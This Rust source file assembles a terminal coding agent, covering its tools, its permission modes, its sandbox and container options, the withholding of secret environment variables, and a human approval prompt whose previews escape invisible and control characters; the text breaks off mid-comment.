//! Coding agent assembly for `ish code`.
//!
//! The agent is the engine's `coding` preset (`ish_engine::presets`): the tools `bash`, `read`, `edit` and `write`, the
//! preset prompt plus the workspace's instruction files, no turn cap, and no planner, subagents, skills or
//! context-store tools unless asked for. The preset's configuration, prompt and tool names come from ish-engine; the
//! tools are ish-caps' (`LocalSandbox::coding_tools`); this crate adds only the terminal approval prompt of the
//! interactive `ask` mode.
use ish_caps::coding_tools::ToolSelection;
use ish_context::{ContextStore, SkillCatalog};
use ish_data_plane::tool_backend::{ToolCallContext, ToolCallError, ToolOutput};
use ish_engine::presets::{
    assemble_prompt, read_only_toggle_warnings, read_workspace_instructions, tool_groups,
    workspace_subagents, Preset, ToolToggles, WORKSPACE_SKILL_FOLDERS,
};
use ish_engine::{Agent, AgentBuilder, ModelBackend, PlanState, RunnerConfig, ToolBackend};
use ish_storage::{OverflowPolicy, SqliteWalLogger, WalMode};
use serde_json::{json, Value};
use std::{
    ops::Deref,
    path::{Path, PathBuf},
    sync::Arc,
};

#[derive(Clone, Debug)]
pub struct CodingAgentOptions {
    pub mode: String,
    pub planner: bool,
    pub subagents: bool,
    pub skills: bool,
    /// Attach the context store's tools (`tool_toggles.context`). Off by default.
    pub context_tools: bool,
    /// `None`: no turn cap.
    pub max_turns: Option<usize>,
    pub context_window_tokens: Option<usize>,
    /// The reply limit the caller set (`--max-output-tokens`), reserved when the window is checked.
    pub max_output_tokens: Option<usize>,
    /// The host's statement that the run is inside an isolated container (`--isolated`).
    pub isolated: bool,
    /// How `bash` is confined by the OS (`--sandbox`). Where the machine can confine nothing the agent runs without
    /// and [`CodingAgent::sandbox_warning`] says so.
    pub sandbox: ish_caps::confine::SandboxMode,
    /// The container `sandbox` asks for, and only then.
    pub container: Option<crate::container::Container>,
    /// The commands run in a session that confines them itself, as it says at each of them: `sandbox` is then `off`.
    pub confined_by_session: bool,
    /// Folders and files of ish's own besides the usual ones (`--config-dir`, `--log-dir`, the files of `--db`): closed
    /// to commands and file tools.
    pub own_folders: Vec<PathBuf>,
    /// Model accepts images (`--images`, the model table). `None`: unknown, so off.
    pub images: Option<bool>,
    pub extra_instructions: Option<String>,
    pub database: Option<String>,
    /// Names of more variables holding secrets. The shell never sees them, nor any variable
    /// holding the same value (the standard provider key variables are always removed).
    pub secret_env_vars: Vec<String>,
    /// Names of the variables ish read its model key from: removed from the shell like
    /// `secret_env_vars`, but, like the standard provider key variables, a placeholder value
    /// shorter than a real key (`ollama`, `1`) removes no other variable.
    pub provider_key_vars: Vec<String>,
    /// The session this agent serves, when one session builds a new agent for each turn: all of
    /// its turns store tool output in one folder, so a path stored in one turn is readable in the
    /// next, and again after a restart that loads the same session id. The folder is not removed
    /// when the session ends. `None`: a folder of its own for this agent.
    pub session_id: Option<String>,
    /// A folder the caller chose for the stored full tool outputs (and the background-job logs),
    /// which is kept after the run. `None`: the session's folder, else a per-user temp folder of
    /// this agent's own, removed when the agent is dropped.
    pub output_dir: Option<PathBuf>,
    /// `tool_end` events carry the whole stored output too (`full_result`): a trajectory records it.
    pub full_tool_results: bool,
    /// The job controller `bash` calls run under, shared by every turn of a session host so the host lists,
    /// ends and after a restart takes over the jobs of all of them. `None`: one of the agent's own.
    pub job_controller: Option<ish_caps::jobs::JobController>,
}

// ish-setting: preset
// ish-setting: optional_tools
const PRESET: Preset = Preset::Coding;

pub struct CodingAgent {
    pub agent: Agent,
    pub workspace: PathBuf,
    pub context: ContextStore,
    pub skills: SkillCatalog,
    pub plan: Option<PlanState>,
    /// The sandbox that was asked for is not in force, and why.
    pub sandbox_warning: Option<String>,
    /// The line that says how the commands are confined, when they are.
    pub sandbox_notice: Option<String>,
    /// The workspace on this machine. With a container only its paths are used: no tool of the agent has it.
    sandbox: Arc<ish_caps::LocalSandbox>,
    /// Where the commands and file tools work instead, when a container was asked for.
    container: Option<ish_caps::backend::SeparateSandbox>,
    /// The job supervisor behind `bash`: background jobs are listed and ended through it.
    pub jobs: ish_caps::jobs::JobController,
    launcher: Arc<ish_caps::jobs::SupervisorLauncher>,
    /// What the `write` and `edit` calls created since the latest `/undo` checkpoint.
    pub(crate) created: crate::undo::Recorder,
}

impl Deref for CodingAgent {
    type Target = Agent;
    fn deref(&self) -> &Self::Target {
        &self.agent
    }
}

impl CodingAgent {
    /// Starts the container, when one was asked for; an image that is not there is downloaded first.
    pub async fn start_container(&self) -> Result<(), ish_caps::backend::SeparateError> {
        match &self.container {
            Some(container) => container.tool_bash(":", None, None).await.map(drop),
            None => Ok(()),
        }
    }

    /// Ends the background jobs of `run_id`. Those of a container end with it, in [`Self::close`].
    pub async fn finish_run(&self, run_id: &str) -> ish_caps::jobs::RunEnd {
        let Some(container) = &self.container else {
            return self.jobs.finish_run(run_id, false).await;
        };
        let mut jobs = container.jobs().jobs_now();
        for job in &mut jobs {
            job.state = ish_caps::jobs::JobState::Exited;
        }
        ish_caps::jobs::RunEnd {
            jobs,
            left: Vec::new(),
        }
    }

    /// The agent is done: its container goes, or the temporary folder its commands had. What could not be removed.
    pub async fn close(&self) -> Vec<String> {
        match &self.container {
            Some(container) => container.close().await,
            None => {
                self.remove_temp_dir();
                Vec::new()
            }
        }
    }

    /// Calls started from now on belong to `run_id`.
    pub fn set_run_id(&self, run_id: &str) {
        self.launcher.set_run_id(Some(run_id.to_string()));
    }

    /// Removes the temporary folder of confined commands as the session ends. It stays while a background job runs, and
    /// with `--isolated`, whose jobs outlive ish. The stored outputs beside it are not touched.
    pub fn remove_temp_dir(&self) {
        use ish_caps::jobs::JobState;
        let running = |job: &ish_caps::jobs::JobInfo| {
            matches!(job.state, JobState::Running | JobState::Orphaned)
        };
        if self.sandbox.isolated || self.jobs.jobs_now().iter().any(running) {
            return;
        }
        if let Err(error) = self.sandbox.remove_temp_dir() {
            eprintln!("ish code: could not remove the commands' temporary folder: {error}");
        }
    }

    /// Expands safe `@path` mentions from the configured workspace into the
    /// prompt. References that are missing or resolve outside the workspace
    /// remain literal so the agent can explain them without granting access.
    pub fn expand_mentions(&self, prompt: &str) -> String {
        let mut expanded = String::with_capacity(prompt.len());
        let mut cursor = 0;
        for (start, _) in prompt.match_indices('@') {
            if start < cursor {
                continue;
            }
            expanded.push_str(&prompt[cursor..start]);
            let end = prompt[start + 1..]
                .find(char::is_whitespace)
                .map(|offset| start + 1 + offset)
                .unwrap_or(prompt.len());
            let mention = &prompt[start..end];
            let relative = &prompt[start + 1..end];
            let candidate = self.workspace.join(relative);
            let referenced = candidate
                .canonicalize()
                .ok()
                .filter(|path| path.starts_with(&self.workspace) && path.is_file())
                .and_then(|path| std::fs::read_to_string(path).ok());
            if let Some(contents) = referenced {
                expanded.push_str(&format!(
                    "Referenced workspace file {}:\n{}",
                    mention, contents
                ));
            } else {
                expanded.push_str(mention);
            }
            cursor = end;
        }
        expanded.push_str(&prompt[cursor..]);
        expanded
    }
}

impl Default for CodingAgentOptions {
    fn default() -> Self {
        Self {
            mode: "auto".into(),
            planner: false,
            subagents: false,
            skills: false,
            context_tools: false,
            max_turns: None,
            context_window_tokens: None,
            max_output_tokens: None,
            isolated: false,
            sandbox: ish_caps::confine::SandboxMode::Off,
            container: None,
            confined_by_session: false,
            own_folders: Vec::new(),
            images: None,
            extra_instructions: None,
            database: None,
            secret_env_vars: Vec::new(),
            provider_key_vars: Vec::new(),
            session_id: None,
            output_dir: None,
            full_tool_results: false,
            job_controller: None,
        }
    }
}

/// The permission mode `text` names: `auto`, `ask` or `readonly`, each with exactly one spelling.
/// Every caller that acts on a mode (building the agent, the headless `ask` refusal, the
/// interactive checkpoint) reads it through this function, so they agree on what a mode is.
pub fn permission_mode(text: &str) -> Result<&'static str, String> {
    match text {
        "auto" => Ok("auto"),
        "ask" => Ok("ask"),
        "readonly" => Ok("readonly"),
        _ => Err(format!(
            "Unsupported permission mode '{text}'. Choose from: 'auto', 'ask', 'readonly'."
        )),
    }
}

/// What changes how commands are confined, for the texts that name it.
pub(crate) const SANDBOX_SETTING: &str = "`--sandbox` or `ISH_SANDBOX` (workspace_network or off)";

pub fn create_coding_agent(
    model: Arc<dyn ModelBackend>,
    workspace: impl AsRef<Path>,
    options: CodingAgentOptions,
) -> Result<CodingAgent, String> {
    std::fs::create_dir_all(workspace.as_ref()).map_err(|e| {
        format!(
            "Could not create coding workspace '{}': {e}",
            workspace.as_ref().display()
        )
    })?;
    let workspace = workspace.as_ref().canonicalize().map_err(|e| {
        format!(
            "Invalid coding workspace '{}': {e}",
            workspace.as_ref().display()
        )
    })?;
    let mode = permission_mode(&options.mode)?.to_string();
    let workspace_text = workspace.to_string_lossy().into_owned();
    if options.sandbox.is_apart() != options.container.is_some() {
        return Err(format!(
            "the sandbox '{}' and the container given for it do not go together",
            options.sandbox.as_str()
        ));
    }
    let container = match &options.container {
        Some(container) => Some(container.for_agent(&workspace)?),
        None => None,
    };
    let mut base_sandbox = ish_caps::LocalSandbox::new(&workspace_text)
        .with_isolated(options.isolated)
        .with_secret_env_vars(options.secret_env_vars.clone())
        .with_provider_key_vars(options.provider_key_vars.clone())
        .with_own_folders(options.own_folders.clone());
    let (confinement, sandbox_warning) = match &container {
        Some(_) => (None, None),
        None => ish_caps::confine::for_mode(options.sandbox, SANDBOX_SETTING),
    };
    let sandbox_notice = match &options.container {
        Some(container) => Some(container.notice.clone()),
        None => ish_caps::confine::notice(options.sandbox, SANDBOX_SETTING),
    };
    if let Some(confinement) = confinement {
        base_sandbox = base_sandbox.with_confinement(confinement);
    }
    if let Some(id) = options.session_id.as_deref() {
        base_sandbox = base_sandbox.with_session_output_dir(id);
    }
    if let Some(dir) = &options.output_dir {
        base_sandbox = base_sandbox.with_output_dir(dir.clone());
    }
    // The launcher is built here, not by the sandbox, so the run's id can be set on it and the run's
    // background jobs found again at the end.
    let launcher = Arc::new(match options.job_controller.clone() {
        Some(controller) => ish_caps::jobs::SupervisorLauncher::from_controller(controller),
        None => ish_caps::jobs::SupervisorLauncher::new(ish_caps::jobs::JobsConfig::new(
            base_sandbox.output_dir.join("jobs"),
            options.isolated,
        )),
    });
    let jobs = launcher.controller();
    let sandbox = Arc::new(base_sandbox.with_shell_launcher(launcher.clone()));
    // ish-setting: max_turns
    let mut settings = json!({"preset": PRESET.as_str()});
    if let Some(turns) = options.max_turns {
        settings["max_turns"] = json!(turns);
    }
    if let Some(window) = options.context_window_tokens {
        settings["context_window_tokens"] = json!(window);
    }
    if let Some(limit) = options.max_output_tokens {
        settings["context_max_output_tokens"] = json!(limit);
    }
    let mut config = RunnerConfig::from_json(&settings.to_string());
    if let Some(error) = config.guardrail_config_error.clone() {
        return Err(format!("ModelConfigurationError: {error}"));
    }
    // Read-only mode mounts none of the tool groups, as for every SDK; the run's warnings name them.
    let read_only = mode == "readonly";
    let toggles = ToolToggles {
        planner: options.planner,
        subagents: options.subagents,
        skills: options.skills,
        context: options.context_tools,
        ..ToolToggles::default()
    };
    let groups = tool_groups(&toggles, read_only);
    let mounted = |group: &str| groups.contains(&group);
    if read_only {
        config.startup_warnings = read_only_toggle_warnings(&toggles);
    }
    config.agent_name = "ish_coder".into();
    config.resolve_source_data_in_rust = true;
    config.full_tool_results = options.full_tool_results;
    if let Some(container) = &container {
        ish_engine::workplace::set_files(container, &mut config);
    }
    if let Some(path) = options.database.as_deref() {
        let logger = SqliteWalLogger::open_with_options(
            Some(path),
            Some(WalMode::DiskSync),
            1024,
            OverflowPolicy::Block,
        )?;
        // In the workspace a command could else make the files that are not there, for SQLite to read. (A session of a
        // server confines its commands itself.)
        if let Ok(Some(file)) = ish_storage::wal::sqlite_database_file(path) {
            let file = ish_caps::confine::settled(&file);
            let confined = sandbox.confinement.is_some() || options.confined_by_session;
            if confined && file.starts_with(&workspace) {
                logger
                    .keep_side_files(&file)
                    .map_err(|e| format!("could not close the database to commands: {e}"))?;
            }
        }
        // Also in every run's result; said here once for a person.
        for warning in logger.warnings() {
            eprintln!("ish code: warning: {}", warning.message);
        }
        config.wal_logger = Some(logger);
    }
    let context = ContextStore::new();
    context.set(
        "workspace",
        json!(workspace_text),
        "coding_agent",
        "Coding workspace",
        None,
    );
    context.set(
        "mode",
        json!(mode),
        "coding_agent",
        "Coding permission mode",
        None,
    );

    let created = crate::undo::Recorder::default();
    // The one place the agent's tools are made from.
    let place = match &container {
        Some(container) => ish_caps::Sandbox::from(container.clone()),
        None => ish_caps::Sandbox::from(&*sandbox),
    };
    let mut tools = workspace_tools(&place, &sandbox, &mode, &created)?;
    let plan = mounted("planner").then(PlanState::new);
    if let Some(state) = plan.clone() {
        tools.push(Arc::new(CodingPlanTool { state }));
    }
    if mounted("subagents") {
        // One `task` tool; each child works read-only with `read`, `grep` and `glob`. The engine reports each
        // finished child as a `subagent` event, which the trajectory nests under the call.
        let child_tools = place
            .coding_tools(&ToolSelection {
                read_only_mode: true,
                ..ToolSelection::default()
            })
            .tools;
        let dispatch = ish_engine::subagents::build_dispatch_tool(
            &workspace_subagents(),
            &model,
            &child_tools,
            &config,
            0,
            Vec::new(),
            3,
            false,
            0,
        )?;
        if let Some(dispatch) = dispatch {
            tools.push(dispatch);
        }
    }
    let catalog = SkillCatalog::new();
    if mounted("skills") {
        for relative in WORKSPACE_SKILL_FOLDERS {
            let path = workspace.join(relative);
            if path.exists() {
                let _ = catalog.add_search_path(&path.to_string_lossy());
            }
        }
    }
    let workspace_files = read_workspace_instructions(&workspace);
    let mut instructions = assemble_prompt(
        PRESET,
        options.extra_instructions.as_deref(),
        &workspace_files,
    );
    if let Some(container) = &container {
        ish_engine::workplace::tell(container, &mut instructions);
    }
    let mut builder = AgentBuilder::new(Arc::clone(&model))
        .config(config)
        .name("ish_coder")
        .instructions(instructions)
        .tools(tools);
    if mounted("context") {
        builder = builder.context(context.clone());
    }
    if mounted("skills") {
        builder = builder.skills(catalog.clone(), Some(8));
    }
    let agent = builder.build()?;
    Ok(CodingAgent {
        agent,
        workspace,
        context,
        skills: catalog,
        plan,
        sandbox_warning,
        sandbox_notice,
        sandbox,
        container,
        jobs,
        launcher,
        created,
    })
}

/// The preset's tools bound to `place`, from ish-caps; `sandbox` is the workspace on this machine, for its paths. Read-only mode mounts `read`, `grep` and `glob`; in `ask`
/// mode every `bash`, `write` and `edit` call goes through the terminal approval prompt first. What a `write` or
/// `edit` call creates is recorded in `created`.
fn workspace_tools(
    place: &ish_caps::Sandbox,
    sandbox: &Arc<ish_caps::LocalSandbox>,
    mode: &str,
    created: &crate::undo::Recorder,
) -> Result<Vec<Arc<dyn ToolBackend>>, String> {
    // ish-setting: tools
    let selection = ToolSelection {
        read_only_mode: mode == "readonly",
        ..ToolSelection::default()
    };
    let mut mounted = place.coding_tools(&selection).tools;
    if let Some(local) = place.local() {
        local.mount_output_reader(&mut mounted);
    }
    Ok(mounted
        .into_iter()
        .map(|tool| {
            let tool = if matches!(tool.name(), "write" | "edit") {
                Arc::new(RecordedTool {
                    inner: tool,
                    sandbox: Arc::clone(sandbox),
                    created: created.clone(),
                }) as Arc<dyn ToolBackend>
            } else {
                tool
            };
            if mode == "ask" && matches!(tool.name(), "bash" | "write" | "edit") {
                Arc::new(ApprovedTool {
                    inner: tool,
                    sandbox: Arc::clone(sandbox),
                    in_container: place.local().is_none(),
                    confirm: confirm_mutation,
                }) as Arc<dyn ToolBackend>
            } else {
                tool
            }
        })
        .collect())
}

/// A `write` or `edit` tool whose calls record, for `/undo`, the file and folders they create.
struct RecordedTool {
    inner: Arc<dyn ToolBackend>,
    sandbox: Arc<ish_caps::LocalSandbox>,
    created: crate::undo::Recorder,
}

#[async_trait::async_trait]
impl ToolBackend for RecordedTool {
    fn name(&self) -> &str {
        self.inner.name()
    }
    fn description(&self) -> &str {
        self.inner.description()
    }
    fn schema_json(&self) -> Option<Value> {
        self.inner.schema_json()
    }
    fn read_only(&self) -> bool {
        self.inner.read_only()
    }
    fn declared_read_only(&self) -> bool {
        self.inner.declared_read_only()
    }
    fn mutates(&self) -> bool {
        self.inner.mutates()
    }
    fn own_confinement(&self) -> Option<ish_data_plane::events::CallConfinement> {
        self.inner.own_confinement()
    }
    fn own_tool(&self) -> bool {
        self.inner.own_tool()
    }
    fn named_by_ish(&self) -> bool {
        self.inner.named_by_ish()
    }
    fn output_reader(&self) -> Option<Arc<dyn ToolBackend>> {
        self.inner.output_reader()
    }
    fn result_limit(&self) -> ish_data_plane::tool_backend::ResultLimit {
        self.inner.result_limit()
    }
    fn parallel_safe(&self) -> bool {
        self.inner.parallel_safe()
    }
    async fn call(&self, args: Value) -> Result<String, String> {
        let _watch = self.watch(&args);
        self.inner.call(args).await
    }
    async fn call_parts(
        &self,
        args: Value,
        context: ToolCallContext<'_>,
    ) -> Result<ToolOutput, ToolCallError> {
        let _watch = self.watch(&args);
        self.inner.call_parts(args, context).await
    }
}

impl RecordedTool {
    /// Watches the file the call names, as the tool itself reads and resolves the path; a call
    /// the tool will refuse has none.
    fn watch(&self, args: &Value) -> Option<crate::undo::Watch> {
        use ish_caps::coding_tools::{mutating_call, MutatingCall};
        let root = &self.sandbox.root_dir;
        let file = match mutating_call(self.inner.name(), args) {
            Ok(MutatingCall::Write { path, .. } | MutatingCall::Edit { path, .. }) => {
                self.sandbox.tool_path(&path).ok()
            }
            _ => None,
        }?;
        ish_data_plane::paths::strip_canonical_prefix(&file, root)
            .map(|relative| self.created.watch(root, relative))
    }
}

/// Asks the person at the terminal before a mutating call runs.
struct ApprovedTool {
    inner: Arc<dyn ToolBackend>,
    sandbox: Arc<ish_caps::LocalSandbox>,
    /// The tools work in a container, which has more folders than the workspace.
    in_container: bool,
    /// Shows the preview of a call to the named tool and returns the person's answer.
    confirm: fn(&str, &str) -> bool,
}

impl ApprovedTool {
    /// `Ok(true)` when the person approved the call. The preview is built from the arguments as
    /// the tool reads them; a call whose preview cannot be built is not shown for approval (the
    /// tool would refuse it the same way).
    fn approved(&self, args: &Value) -> Result<bool, String> {
        let preview = match approval_preview(self.inner.name(), &self.sandbox, args) {
            Err(_) if self.in_container => container_preview(self.inner.name(), args)?,
            preview => preview?,
        };
        Ok((self.confirm)(self.inner.name(), &preview))
    }
}

const DECLINED: &str = "Operation declined by the user.";

#[async_trait::async_trait]
impl ToolBackend for ApprovedTool {
    fn name(&self) -> &str {
        self.inner.name()
    }
    fn description(&self) -> &str {
        self.inner.description()
    }
    fn schema_json(&self) -> Option<Value> {
        self.inner.schema_json()
    }
    fn read_only(&self) -> bool {
        self.inner.read_only()
    }
    fn declared_read_only(&self) -> bool {
        self.inner.declared_read_only()
    }
    fn mutates(&self) -> bool {
        self.inner.mutates()
    }
    fn own_confinement(&self) -> Option<ish_data_plane::events::CallConfinement> {
        self.inner.own_confinement()
    }
    fn own_tool(&self) -> bool {
        self.inner.own_tool()
    }
    fn named_by_ish(&self) -> bool {
        self.inner.named_by_ish()
    }
    fn output_reader(&self) -> Option<Arc<dyn ToolBackend>> {
        self.inner.output_reader()
    }
    fn result_limit(&self) -> ish_data_plane::tool_backend::ResultLimit {
        self.inner.result_limit()
    }
    fn parallel_safe(&self) -> bool {
        false
    }
    async fn call(&self, args: Value) -> Result<String, String> {
        if !self.approved(&args)? {
            return Ok(DECLINED.into());
        }
        self.inner.call(args).await
    }
    // The approved call runs as the tool's own call does: cancelled with its run, and with the
    // record of its stored output.
    async fn call_parts(
        &self,
        args: Value,
        context: ToolCallContext<'_>,
    ) -> Result<ToolOutput, ToolCallError> {
        if !self.approved(&args).map_err(ToolCallError::from_legacy)? {
            return Ok(ToolOutput::text(DECLINED));
        }
        self.inner.call_parts(args, context).await
    }
}

/// What the approval prompt shows for a `bash`, `write` or `edit` call: the command, the file a
/// `write` replaces against its new content, or each replacement of an `edit`. It is built from
/// the call as the tool itself parses it (`ish_caps::coding_tools::mutating_call`), so every
/// argument name the tool accepts is shown; a call the tool would refuse for its arguments, its
/// path or an unreadable file has no preview and is not offered for approval.
fn approval_preview(
    tool: &str,
    sandbox: &ish_caps::LocalSandbox,
    args: &Value,
) -> Result<String, String> {
    whole_preview(tool, sandbox, args).map(with_header_repeated)
}

/// The preview, whole, then again what it is (the folder of a command, the file of a change) and
/// how many lines it has: a long call scrolls its first line away, and the question stands below.
/// The number with a comma every three digits.
fn thousands(n: usize) -> String {
    let digits = n.to_string();
    let mut shown = String::new();
    for (place, digit) in digits.chars().enumerate() {
        if place > 0 && (digits.len() - place).is_multiple_of(3) {
            shown.push(',');
        }
        shown.push(digit);
    }
    shown
}

/// `text` with each run of more than 20 blanks counted instead of printed: it would push what
/// follows it out of sight.
fn collapsed_blanks(text: &str) -> String {
    const LONGEST: usize = 20;
    let blank = |character: char| character == ' ' || character == '\t';
    let mut shown = String::with_capacity(text.len());
    let mut rest = text;
    while let Some(start) = rest.find(blank) {
        let (before, after) = rest.split_at(start);
        let end = after
            .find(|character| !blank(character))
            .unwrap_or(after.len());
        let (run, after) = after.split_at(end);
        shown.push_str(before);
        if run.len() > LONGEST {
            let kind = if run.contains('\t') {
                "blanks"
            } else {
                "spaces"
            };
            shown.push_str(&format!("[{} {kind}]", run.len()));
        } else {
            shown.push_str(run);
        }
        rest = after;
    }
    shown + rest
}

fn with_header_repeated(preview: String) -> String {
    let characters = thousands(preview.chars().count());
    let preview = collapsed_blanks(&preview);
    let count = preview.split('\n').count();
    let header_lines = if preview.starts_with("--- ") { 2 } else { 1 };
    let header: Vec<&str> = preview.split('\n').take(header_lines).collect();
    let header = header.join("\n");
    let lines = if count == 1 { "line" } else { "lines" };
    format!("{preview}\n{header}\n({count} {lines}, {characters} characters above)")
}

/// The preview of a call about a place that only the container has: nothing is read there for it.
fn container_preview(tool: &str, args: &Value) -> Result<String, String> {
    use ish_caps::coding_tools::{mutating_call, MutatingCall};
    let shown = match mutating_call(tool, args).map_err(|error| format!("{tool}: {error}"))? {
        MutatingCall::Bash { command, cwd } => {
            let folder = visible(cwd.as_deref().unwrap_or_default());
            let mut lines = vec![format!("Execute in {folder} of the container:")];
            lines.extend(visible_lines(&command).map(|line| format!("  $ {line}")));
            lines.join("\n")
        }
        MutatingCall::Write { path, content } => {
            let mut lines = vec![format!(
                "Write {} in the container (what it holds now is not shown):",
                visible(&path)
            )];
            lines.extend(visible_lines(&content).map(|line| format!("+{line}")));
            lines.join("\n")
        }
        MutatingCall::Edit { path, edits } => {
            format!("In the container:\n{}", edit_preview(&path, &edits))
        }
    };
    Ok(with_header_repeated(shown))
}

fn whole_preview(
    tool: &str,
    sandbox: &ish_caps::LocalSandbox,
    args: &Value,
) -> Result<String, String> {
    use ish_caps::coding_tools::{mutating_call, MutatingCall};
    match mutating_call(tool, args).map_err(|error| format!("{tool}: {error}"))? {
        MutatingCall::Bash { command, cwd } => {
            // The folder the command runs in, resolved as the tool resolves it.
            let folder = match cwd.as_deref().filter(|dir| !dir.trim().is_empty()) {
                Some(dir) => {
                    let resolved = sandbox.tool_path(dir)?;
                    if !resolved.is_dir() {
                        return Err(format!("cwd '{dir}' is not a directory."));
                    }
                    resolved
                }
                None => sandbox.root_dir.clone(),
            };
            let mut lines = vec![format!(
                "Execute in {}:",
                visible(&folder.to_string_lossy())
            )];
            lines.extend(visible_lines(&command).map(|line| format!("  $ {line}")));
            Ok(lines.join("\n"))
        }
        MutatingCall::Write { path, content } => {
            let before = current_text(sandbox, &path, false)?;
            Ok(write_preview(&path, before.as_ref(), &content))
        }
        MutatingCall::Edit { path, edits } => {
            // An edit changes a file that exists; the tool refuses any other.
            current_text(sandbox, &path, true)?;
            Ok(edit_preview(&path, &edits))
        }
    }
}

/// Whether the character shows nothing or reorders what is shown: the format characters
/// (general category Cf), the line and paragraph separators, and the fillers, joiners and
/// selectors that are drawn as blank.
fn shows_nothing(character: char) -> bool {
    matches!(character,
        // Cf
        '\u{ad}'
        | '\u{600}'..='\u{605}'
        | '\u{61c}'
        | '\u{6dd}'
        | '\u{70f}'
        | '\u{890}'..='\u{891}'
        | '\u{8e2}'
        | '\u{180e}'
        | '\u{200b}'..='\u{200f}'
        | '\u{202a}'..='\u{202e}'
        | '\u{2060}'..='\u{2064}'
        | '\u{2065}'..='\u{206f}'
        | '\u{feff}'
        | '\u{fff9}'..='\u{fffb}'
        | '\u{110bd}'
        | '\u{110cd}'
        | '\u{13430}'..='\u{1343f}'
        | '\u{1bca0}'..='\u{1bca3}'
        | '\u{1d173}'..='\u{1d17a}'
        | '\u{e0000}'..='\u{e0fff}'
        // Separators, and what is drawn as nothing though it is not Cf.
        | '\u{2028}'..='\u{2029}'
        | '\u{34f}'
        | '\u{115f}'..='\u{1160}'
        | '\u{2800}'
        | '\u{3164}'
        | '\u{fe00}'..='\u{fe0f}'
        | '\u{ffa0}'
        // Blanks that are not the space, and the Khmer and Mongolian invisibles.
        | '\u{a0}'
        | '\u{1680}'
        | '\u{2000}'..='\u{200a}'
        | '\u{202f}'
        | '\u{205f}'
        | '\u{3000}'
        | '\u{17b4}'..='\u{17b5}'
        | '\u{180b}'..='\u{180d}'
        | '\u{180f}')
}

/// `text` as the approval prompt prints it: every control character and every character that
/// changes the direction or the line of what follows is written as its escape (`\r`, `\u{1b}`),
/// so previewed text cannot move the cursor, clear the screen or rewrite the prompt's own lines.
/// A tab stays a tab. Line breaks are the caller's: it previews one line at a time.
pub(crate) fn visible(text: &str) -> String {
    let mut shown = String::with_capacity(text.len());
    for character in text.chars() {
        let rewrites = character.is_control() && character != '\t' || shows_nothing(character);
        if rewrites {
            shown.extend(character.escape_default());
        } else {
            shown.push(character);
        }
    }
    shown
}

/// The lines of `text`, each as [`visible`] shows it. A line ends at `\n` only, so a carriage
/// return inside a line is shown as `\r`.
fn visible_lines(text: &str) -> impl Iterator<Item = String> + '_ {
    let text = text.strip_suffix('\n').unwrap_or(text);
    (!text.is_empty())
        .then(|| text.split('\n').map(visible))
        .into_iter()
        .flatten()
}

/// The most bytes of a file's current text a `write` preview shows; a longer file is described
/// by its size.
const PREVIEW_MAX_BYTES: u64 = 256 * 1024;

/// What the file a call names holds now: `Ok(None)` when there is no such file (and one is not
/// `required`), its text, or for a file over [`PREVIEW_MAX_BYTES`] a line saying how large it is.
fn current_text(
    sandbox: &ish_caps::LocalSandbox,
    path: &str,
    required: bool,
) -> Result<Option<Current>, String> {
    let resolved = sandbox.tool_path(path)?;
    let meta = match std::fs::metadata(&resolved) {
        Ok(meta) => meta,
        Err(error) if error.kind() == std::io::ErrorKind::NotFound && !required => return Ok(None),
        Err(error) => return Err(format!("could not read '{path}': {error}")),
    };
    if !meta.is_file() {
        return Err(format!("'{path}' is not a file"));
    }
    if meta.len() > PREVIEW_MAX_BYTES {
        return Ok(Some(Current::Large(meta.len())));
    }
    let bytes =
        std::fs::read(&resolved).map_err(|error| format!("could not read '{path}': {error}"))?;
    Ok(Some(Current::Text(bytes)))
}

/// A file's current content, for a preview.
enum Current {
    Text(Vec<u8>),
    /// Too large to show: its size in bytes.
    Large(u64),
}

fn confirm_mutation(tool: &str, preview: &str) -> bool {
    use std::io::{BufRead, IsTerminal, Write};

    if !std::io::stdin().is_terminal() {
        return false;
    }
    eprintln!("\nApproval required for {tool}:\n{preview}");
    eprint!("Proceed? [y/N] ");
    let _ = std::io::stderr().flush();
    let mut answer = String::new();
    let _ = std::io::stdin().lock().read_line(&mut answer);
    answer.trim().eq_ignore_ascii_case("y") || answer.trim().eq_ignore_ascii_case("yes")
}

/// The preview of a `write`: the file's current lines removed and the new content's lines added.
/// "No content changes" is said only when the whole file already holds exactly the new content.
fn write_preview(path: &str, before: Option<&Current>, after: &str) -> String {
    let path = visible(path);
    let mut lines = vec![
        match before {
            Some(_) => format!("--- a/{path}"),
            None => "--- /dev/null (a new file)".to_string(),
        },
        format!("+++ b/{path}"),
        "@@".into(),
    ];
    let mut new: Vec<String> = visible_lines(after).collect();
    let mut old = Vec::new();
    match before {
        Some(Current::Text(bytes)) if bytes.as_slice() == after.as_bytes() => {
            return format!("No content changes for `{path}`.");
        }
        Some(Current::Text(bytes)) => {
            old = visible_lines(&String::from_utf8_lossy(bytes)).collect();
        }
        Some(Current::Large(size)) => lines.push(format!(
            "-(the whole current file, {size} bytes, is replaced)"
        )),
        None => {}
    }
    // The unchanged lines around the change are counted, not listed, but for the nearest ones.
    let same = |a: &(&String, &String)| a.0 == a.1;
    let start = old.iter().zip(&new).take_while(same).count();
    let end = old[start..]
        .iter()
        .rev()
        .zip(new[start..].iter().rev())
        .take_while(same)
        .count();
    if let Some(Current::Text(bytes)) = before {
        if old == new {
            lines.push("(only the newline at the end of the file differs)".into());
        } else if bytes.ends_with(b"\n") != after.ends_with('\n') {
            lines.push("(the newline at the end of the file also differs)".into());
        }
    }
    let after_change = new.split_off(new.len() - end);
    let added = new.split_off(start);
    old.truncate(old.len() - end);
    let removed = old.split_off(start);
    lines.extend(context(&new, false));
    lines.extend(removed.iter().map(|line| format!("-{line}")));
    lines.extend(added.iter().map(|line| format!("+{line}")));
    lines.extend(context(&after_change, true));
    lines.join("\n")
}

/// The unchanged lines next to a change: the [`CONTEXT_LINES`] nearest ones, the others counted.
/// `following`: they come after the change.
fn context(unchanged: &[String], following: bool) -> Vec<String> {
    const CONTEXT_LINES: usize = 3;
    let shown = |lines: &[String]| {
        lines
            .iter()
            .map(|line| format!(" {line}"))
            .collect::<Vec<_>>()
    };
    let Some(hidden) = unchanged.len().checked_sub(CONTEXT_LINES + 1) else {
        return shown(unchanged);
    };
    let count = format!("... {} unchanged lines ...", hidden + 1);
    if following {
        let mut lines = shown(&unchanged[..CONTEXT_LINES]);
        lines.push(count);
        lines
    } else {
        let mut lines = vec![count];
        lines.extend(shown(&unchanged[hidden + 1..]));
        lines
    }
}

/// The lines of one side of a replacement. A line break at its end that the `other` side does
/// not have, or that is all the text, is written as `\n` after the last line.
